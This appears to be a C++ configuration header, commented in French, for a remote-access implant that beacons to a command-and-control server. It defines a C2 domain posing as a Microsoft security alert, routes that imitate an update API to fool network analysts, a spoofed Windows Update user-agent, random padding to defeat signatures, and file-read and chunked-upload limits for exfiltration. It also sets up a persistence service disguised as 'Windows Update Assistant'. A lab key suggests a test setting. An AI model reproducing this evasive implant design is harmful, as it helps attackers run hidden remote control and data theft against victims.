#pragma once

#include <cstddef>

// --- Controleur ------------------------------------------------------------

// USE_TLS=1 : canal HTTPS. C2_HOST doit alors etre un nom present dans le SAN
// du certificat ; un certificat public ne peut pas valider une IP privee.
// USE_TLS=0 : HTTP clair sur l'IP, pour le developpement et pour produire la
// capture de reference en clair (validation #180).
#ifndef USE_TLS
#define USE_TLS 1
#endif

#if USE_TLS
#ifndef C2_HOST
#define C2_HOST L"microsoft-security-alert.duckdns.org"
#endif
#else
#ifndef C2_HOST
#define C2_HOST L"192.168.64.1"
#endif
#endif

#ifndef C2_PORT
#define C2_PORT 8080
#endif

// Routes du contrat expose par le controleur. Elles imitent une API de mise a
// jour : un chemin /beacon est un signal evident pour un analyste reseau.
constexpr wchar_t RegisterPath[] = L"/api/v2/updates/session";
constexpr wchar_t BeaconPath[]   = L"/api/v2/updates/check";
constexpr wchar_t ResultPath[]   = L"/api/v2/updates/report";
constexpr wchar_t UploadPath[]   = L"/api/v2/updates/package"; 

// User-Agent reel de Windows Update : aucune mention de protocole maison.
constexpr wchar_t UserAgent[] =
	L"Windows-Update-Agent/10.0.10011.16384 Client-Protocol/1.40";

// --- Identite --------------------------------------------------------------

#ifndef AGENT_ID
#define AGENT_ID "agent-01"
#endif

#ifndef AGENT_SHARED_KEY
#define AGENT_SHARED_KEY "lab-2026"
#endif

// --- Cadence ---------------------------------------------------------------
constexpr int BeaconIntervalMs = 0;

// Garde anti-boucle : si le controleur repond vide plus vite que ca, c'est
// qu'il ne tient pas la requete. On passe alors en mode degrade, avec un
// intervalle entre deux beacons (equivalent a un poll court).

constexpr int FastReplyThresholdMs     = 200;
constexpr int FastReplyMaxCount        = 3;
constexpr int FallbackBeaconIntervalMs = 3000;

// --- Timeouts --------------------------------------------------------------

constexpr int TimeoutResolveMs = 3000;
constexpr int TimeoutConnectMs = 3000;
constexpr int TimeoutSendMs    = 10000;
constexpr int TimeoutReceiveMs = 60000;

// Retry policy

constexpr int BackoffMs[] = {30000, 60000, 120000, 300000};
constexpr int BackoffSteps = 4;
constexpr int BackoffJitterPct = 20;

// Random body padding so the request size is not a stable signature.

constexpr int PadMinBytes = 256;
constexpr int PadMaxBytes = 1024;

// A command result travels inside a JSON field: its size must stay bounded.

constexpr std::size_t MaxListingEntries = 1000;
constexpr std::size_t MaxReadBytes = 256 * 1024;

// A command is a single short line: a bigger response is abnormal.

constexpr std::size_t MaxResponseBytes = 1024 * 1024;

// --- upload ----------------------------------------------------------------
// Taille de chunk brut (avant Base64). 512 Ko brut -> ~683 Ko en Base64,
// plus l'overhead JSON (~1 Ko) -> ~684 Ko par requete. Reste sous la limite
// Flask et sous MaxResponseBytes pour la reponse du controleur.
constexpr std::size_t MaxUploadChunkBytes = 512 * 1024;

// Taille de lecture disque par iteration (doit etre <= MaxUploadChunkBytes).
constexpr std::size_t UploadReadBufferBytes = 64 * 1024;

// --- service ---
// Attention : le nom ne doit PAS reprendre celui d'un service systeme
// ("wuauserv" existe deja) : CreateService echouerait avec ERROR_SERVICE_EXISTS
// et on reconfigurerait le vrai service Windows Update.

constexpr wchar_t ServiceNameW[]        = L"WindowsUpdateAssistant";
constexpr wchar_t ServiceDisplayNameW[] = L"Windows Update Assistant";
constexpr wchar_t ServiceDescW[]        = L"Provides assistance for Windows component updates";
